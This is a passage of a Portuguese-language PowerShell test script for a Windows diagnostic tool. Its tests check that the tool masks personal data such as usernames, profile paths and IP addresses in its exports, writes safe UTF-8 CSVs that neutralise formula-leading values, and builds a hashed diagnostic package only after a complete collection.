    $network = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-NetworkInventory"
    }, $true)
    $processes = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-ProcessInventory"
    }, $true)
    $refresh = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Refresh-All"
    }, $true)
    if ($null -eq $snapshot -or $null -eq $network -or $null -eq $processes -or $null -eq $refresh) {
        throw "Uma das funções de snapshot/coleta não foi encontrada."
    }
    if (([regex]::Matches($snapshot.Extent.Text, 'Get-CimInstance\s+Win32_Process')).Count -ne 1 -or
        $network.Extent.Text -notmatch 'Get-ProcessSnapshot' -or
        $processes.Extent.Text -notmatch 'Get-ProcessSnapshot') {
        throw "Rede e Processos não compartilham a consulta Win32_Process."
    }
    if ($network.Extent.Text -match 'Get-CimInstance\s+Win32_Process' -or
        $processes.Extent.Text -match 'Get-CimInstance\s+Win32_Process') {
        throw "Uma das abas ainda consulta Win32_Process diretamente."
    }
    if ($refresh.Extent.Text -notmatch '\$script:ProcessSnapshot\s*=\s*\$null') {
        throw "O snapshot não é renovado no início de cada coleta."
    }
}

Invoke-Test "Rede e Serviços compartilham uma única consulta de serviços do Windows" {
    $snapshot = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-ServiceSnapshot"
    }, $true)
    $network = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-NetworkInventory"
    }, $true)
    $services = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-ServiceInventory"
    }, $true)
    $refresh = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Refresh-All"
    }, $true)
    if ($null -eq $snapshot -or $null -eq $network -or $null -eq $services -or $null -eq $refresh) {
        throw "Uma das funções de snapshot/coleta não foi encontrada."
    }
    if (([regex]::Matches($snapshot.Extent.Text, 'Get-CimInstance\s+Win32_Service')).Count -ne 1 -or
        $network.Extent.Text -notmatch 'Get-ServiceSnapshot' -or
        $services.Extent.Text -notmatch 'Get-ServiceSnapshot') {
        throw "Rede e Serviços não compartilham a consulta Win32_Service."
    }
    if ($network.Extent.Text -match 'Get-CimInstance\s+Win32_Service' -or
        $services.Extent.Text -match 'Get-CimInstance\s+Win32_Service') {
        throw "Uma das abas ainda consulta Win32_Service diretamente."
    }
    if ($refresh.Extent.Text -notmatch '\$script:ServiceSnapshot\s*=\s*\$null') {
        throw "O snapshot de serviços não é renovado no início de cada coleta."
    }
}

Invoke-Test "Censura global mascara perfil pessoal e preserva o restante do caminho" {
    $profile = [Environment]::GetFolderPath([Environment+SpecialFolder]::UserProfile)
    if ([string]::IsNullOrWhiteSpace($profile)) { $profile = [string]$env:USERPROFILE }
    if ([string]::IsNullOrWhiteSpace($profile)) { throw "Perfil de teste indisponível." }
    $sample = $profile + "\AppData\Local\Vendor\app.exe"
    $actual = Protect-ExportValue -Value $sample
    if ($actual.Contains($profile)) { throw "O perfil pessoal permaneceu exposto." }
    if (-not $actual.EndsWith("AppData\Local\Vendor\app.exe")) { throw "O restante do caminho técnico não foi preservado." }
}

Invoke-Test "Objeto de metadados é censurado antes da serialização JSON, inclusive em estruturas aninhadas" {
    $oldUser = $env:USERNAME
    try {
        $env:USERNAME = "Jose"
        $metadata = [ordered]@{
            usuario = "Jose"
            etapas = @([pscustomobject]@{ responsavel = "Jose"; registros = 3 })
            arquivos = @([pscustomobject]@{ nome = "processos.csv"; tamanho_bytes = 123 })
        }
        $protected = Protect-ExportObject -InputObject $metadata
        $json = $protected | ConvertTo-Json -Depth 6
        if ($json -match '(?i)"usuario"\s*:\s*"Jose"') { throw "O nome do usuário permaneceu no JSON." }
        if ($json -notmatch '(?i)"usuario"\s*:\s*"%USERNAME%"') { throw "O campo usuário não recebeu o marcador esperado." }
        if ($json -notmatch '(?i)"responsavel"\s*:\s*"%USERNAME%"') { throw "A censura não percorreu objetos aninhados." }
        if ($json -notmatch '"tamanho_bytes"\s*:\s*123') { throw "Um valor numérico foi alterado indevidamente." }
    } finally {
        $env:USERNAME = $oldUser
    }
}

Invoke-Test "Censura preserva versão de driver com quatro grupos numéricos" {
    $table = [System.Data.DataTable]::new()
    [void]$table.Columns.Add("Versão", [string])
    [void]$table.Columns.Add("Endereço remoto", [string])
    $row = $table.NewRow()
    $row["Versão"] = "2.3.4.5"
    $row["Endereço remoto"] = "203.0.113.45:443"
    [void]$table.Rows.Add($row)
    $path = Join-Path ([System.IO.Path]::GetTempPath()) ("pc-inspector-version-" + [guid]::NewGuid().ToString("N") + ".csv")
    try {
        Write-ExportCsv -Table $table -Path $path -MaskSensitiveData $true
        $content = [System.IO.File]::ReadAllText($path, [System.Text.Encoding]::UTF8)
        if (-not $content.Contains("2.3.4.5")) { throw "A versão do driver foi alterada pela máscara." }
        if (-not $content.Contains("203.0.*.*:443")) { throw "O endereço IPv4 deixou de ser mascarado." }
    } finally {
        Remove-Item -LiteralPath $path -Force -ErrorAction SilentlyContinue
    }
}

Invoke-Test "Censura global mascara computador e usuário sem alterar nomes de fabricantes" {
    $oldComputer = $env:COMPUTERNAME
    $oldUser = $env:USERNAME
    try {
        $env:COMPUTERNAME = "PC-TESTE"
        $env:USERNAME = "ana"
        $actual = Protect-ExportValue -Value "PC-TESTE\ana executa Vendor Anaconda Tools"
        Assert-Equal "Identity masking" "%COMPUTERNAME%\%USERNAME% executa Vendor Anaconda Tools" $actual
    } finally {
        $env:COMPUTERNAME = $oldComputer
        $env:USERNAME = $oldUser
    }
}

Invoke-Test "Censura global mascara IPv4 público e preserva a porta" {
    Assert-Equal "Public IPv4" "Conexão 203.0.*.*:443" (Protect-ExportValue -Value "Conexão 203.0.113.45:443")
}

Invoke-Test "Censura global preserva prefixo privado IPv4 e loopback" {
    Assert-Equal "Private IPv4" "Destino 192.168.10.*" (Protect-ExportValue -Value "Destino 192.168.10.25")
    Assert-Equal "Loopback IPv4" "Local 127.0.0.1" (Protect-ExportValue -Value "Local 127.0.0.1")
}

Invoke-Test "Censura global mascara endpoint IPv6 e preserva a porta" {
    $actual = Protect-ExportValue -Value "Destino [2001:db8:1234:5678:abcd:ef01:2345:6789]:443"
    if (-not $actual.Contains("[2001:0db8:1234:5678:****:****:****:****]:443")) {
        throw "IPv6 não foi mascarado: $actual"
    }
}

Invoke-Test "Cópia aplica a proteção global em todas as células, não só na aba Rede" {
    $copyFunction = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Copy-CurrentTab"
    }, $true)
    if ($null -eq $copyFunction -or $copyFunction.Extent.Text -notmatch 'Protect-ExportValue' -or
        $copyFunction.Extent.Text -notmatch '\$MaskSensitiveData') {
        throw "A cópia não aplica a proteção centralizada aos dados exportados."
    }
    if ($copyFunction.Extent.Text -match '\$tab\s+-eq\s+\$tabNetwork.*Mask') {
        throw "A censura ainda está condicionada à aba Rede."
    }
}

Invoke-Test "Menu de cópia oferece explicitamente as versões censurada e integral" {
    $handlerStart = $sourceText.IndexOf('$copyTab.Add_Click({')
    $handlerEnd = $sourceText.IndexOf('$adminButton.Add_Click({', $handlerStart)
    if ($handlerStart -lt 0 -or $handlerEnd -le $handlerStart) { throw "Handler do botão Copiar aba não localizado." }
    $handler = $sourceText.Substring($handlerStart, $handlerEnd - $handlerStart)
    if ($handler -notmatch 'Copiar com censura' -or $handler -notmatch 'Copiar sem censura' -or
        $handler -notmatch 'MaskSensitiveData') {
        throw "As duas modalidades de cópia não estão disponíveis."
    }
}


Invoke-Test "CSV neutraliza valores iniciados por operadores de fórmula" {
    $tabFormula = ([string][char]9) + "=1+1"
    foreach ($value in @("=1+1", "+SUM(A1:A2)", "-1+2", "@SUM(A1)", $tabFormula, "  =1+1")) {
        $actual = ConvertTo-SafeCsvValue -Value $value
        if (-not $actual.StartsWith("'")) { throw "Valor perigoso não foi neutralizado: [$value]" }
    }
    Assert-Equal "Texto comum preservado" "Microsoft Windows" (ConvertTo-SafeCsvValue -Value "Microsoft Windows")
    Assert-Equal "Vazio preservado" "" (ConvertTo-SafeCsvValue -Value "")
}

Invoke-Test "CSV escapa aspas e preserva delimitadores e quebras de linha" {
    $inputValue = 'Texto com "aspas", vírgula' + [char]13 + [char]10 + 'e nova linha'
    $expected = '"Texto com ""aspas"", vírgula' + [char]13 + [char]10 + 'e nova linha"'
    Assert-Equal "CSV escaping" $expected (ConvertTo-CsvField -Value $inputValue)
}

Invoke-Test "Censura global mascara zona de escopo de IPv6" {
    $actual = Protect-ExportValue -Value "Destino [fe80::1234%Ethernet0]:443"
    if (-not $actual.Contains("[fe80:0000:0000:0000:****:****:****:****%*]:443")) {
        throw "A zona de escopo IPv6 ou o endereço permaneceu exposto: $actual"
    }
}


Invoke-Test "CSV compartilhável grava UTF-8, mascara dados e neutraliza fórmulas" {
    $profile = [Environment]::GetFolderPath([Environment+SpecialFolder]::UserProfile)
    if ([string]::IsNullOrWhiteSpace($profile)) { $profile = [string]$env:USERPROFILE }
    $table = [System.Data.DataTable]::new()
    [void]$table.Columns.Add("Campo", [string])
    [void]$table.Columns.Add("Valor", [string])

    $row = $table.NewRow()
    $row["Campo"] = "IP"
    $row["Valor"] = "203.0.113.45:443"
    [void]$table.Rows.Add($row)

    $row = $table.NewRow()
    $row["Campo"] = "Fórmula"
    $row["Valor"] = "=1+1"
    [void]$table.Rows.Add($row)

    $row = $table.NewRow()
    $row["Campo"] = "Texto"
    $row["Valor"] = 'Texto com "aspas", vírgula'
    [void]$table.Rows.Add($row)

    if (-not [string]::IsNullOrWhiteSpace($profile)) {
        $row = $table.NewRow()
        $row["Campo"] = "Caminho"
        $row["Valor"] = $profile + "\AppData\Local\Vendor\app.exe"
        [void]$table.Rows.Add($row)
    }

    $path = Join-Path ([System.IO.Path]::GetTempPath()) ("pc-inspector-" + [guid]::NewGuid().ToString("N") + ".csv")
    try {
        Write-ExportCsv -Table $table -Path $path -MaskSensitiveData $true
        $content = [System.IO.File]::ReadAllText($path, [System.Text.Encoding]::UTF8)
        $bytes = [System.IO.File]::ReadAllBytes($path)
        if ($bytes.Length -lt 3 -or $bytes[0] -ne 0xEF -or $bytes[1] -ne 0xBB -or $bytes[2] -ne 0xBF) {
            throw "O CSV não foi gravado com BOM UTF-8."
        }
        if (-not $content.Contains("203.0.*.*:443")) { throw "O IPv4 público não foi censurado no CSV." }
        if ($content.Contains("203.0.113.45")) { throw "O IPv4 original permaneceu no CSV compartilhável." }
        if (-not $content.Contains("'=1+1")) { throw "A fórmula não foi neutralizada no CSV." }
        if (-not $content.Contains('""aspas""')) { throw "As aspas internas não foram escapadas corretamente." }
        if (-not [string]::IsNullOrWhiteSpace($profile)) {
            if ($content.Contains($profile)) { throw "O caminho do perfil permaneceu exposto no CSV." }
            if (-not $content.Contains("%USERPROFILE%\AppData\Local\Vendor\app.exe")) {
                throw "O restante útil do caminho não foi preservado."
            }
        }
    } finally {
        Remove-Item -LiteralPath $path -Force -ErrorAction SilentlyContinue
    }
}

Invoke-Test "Pacote completo define as oito abas e as duas modalidades de saída" {
    $exportFunction = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Export-DiagnosticPackage"
    }, $true)
    if ($null -eq $exportFunction) { throw "Função de exportação do pacote não encontrada." }
    $body = $exportFunction.Extent.Text
    foreach ($file in @("visao-geral.csv","rede.csv","processos.csv","usuarios.csv","inicializacao.csv","protecao.csv","servicos.csv","drivers.csv")) {
        if (-not $body.Contains($file)) { throw "Arquivo ausente no pacote: $file" }
    }
    if ($body -notmatch '"completo"' -or $body -notmatch '"compartilhavel"' -or
        $body -notmatch 'resumo\.txt' -or $body -notmatch 'metadados\.json') {
        throw "As duas modalidades ou seus arquivos de contexto estão incompletos."
    }
    if ($body -notmatch 'Get-FileHash.*SHA256' -or $body -notmatch 'sha256\s*=') {
        throw "O pacote não registra a integridade SHA-256 dos CSVs."
    }
    if ($body -notmatch 'branch_origem' -or $body -notmatch 'commit_origem' -or $body -notmatch 'arvore_de_trabalho') {
        throw "Os metadados não identificam a origem do código e o estado local."
    }
}

Invoke-Test "Pacote só é liberado após coleta completa e sem falhas" {
    $refresh = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Refresh-All"
    }, $true)
    $exportFunction = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Export-DiagnosticPackage"
    }, $true)
    if ($null -eq $refresh -or $null -eq $exportFunction) { throw "Funções de coleta/exportação não encontradas." }
    if ($refresh.Extent.Text -notmatch '\$script:LastRefreshComplete\s*=\s*\$false' -or
        $refresh.Extent.Text -notmatch '\$script:RefreshFailures\.Count\s+-eq\s+0' -or
        $refresh.Extent.Text -notmatch '\$exportPackage\.Enabled\s*=\s*\$script:LastRefreshComplete') {
        throw "A disponibilidade do pacote não acompanha o estado real da coleta."
    }
    if ($exportFunction.Extent.Text -notmatch 'if\s*\(-not\s+\$script:LastRefreshComplete\)') {
        throw "A função permite exportar uma coleta parcial ou desatualizada."
    }
}

Invoke-Test "Etapas registram conclusão, falha e cancelamento separadamente" {
    $stage = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Invoke-RefreshStage"
    }, $true)
    if ($null -eq $stage) { throw "Função de etapa de coleta não encontrada." }
    foreach ($state in @("Em andamento","Concluída","Falhou","Cancelada")) {
        if (-not $stage.Extent.Text.Contains($state)) { throw "Estado de etapa ausente: $state" }
    }
}

Invoke-Test "Botão Gerar pacote chama a rotina de exportação" {
    if ($sourceText -notmatch '\$exportPackage\.Text\s*=\s*"Gerar pacote"' -or
        $sourceText -notmatch '\$exportPackage\.Add_Click\(\{\s*Export-DiagnosticPackage\s*\}\)') {
        throw "O botão de geração do pacote não está ligado à rotina."
    }
}


Invoke-Test "Pacotes locais são ignorados pelo Git por padrão" {
    $ignorePath = Join-Path $projectRoot ".gitignore"
    if (-not [System.IO.File]::Exists($ignorePath)) { throw "Arquivo .gitignore não encontrado." }
    $ignoreText = [System.IO.File]::ReadAllText($ignorePath)
    if ($ignoreText -notmatch '(?m)^coletas-locais/\r?$') {
        throw "A pasta de relatórios locais não está protegida contra commits acidentais."
    }
}

Write-Host ""
Write-Host ("Resultado: {0} aprovado(s), {1} falha(s)." -f $script:Passed, $script:Failed)
Write-Host "O script principal foi analisado e funções auxiliares foram carregadas; nenhuma coleta do Windows foi executada. O teste de CSV usou e removeu um arquivo temporário."

if ($script:Failed -gt 0) {
    exit 1
}

exit 0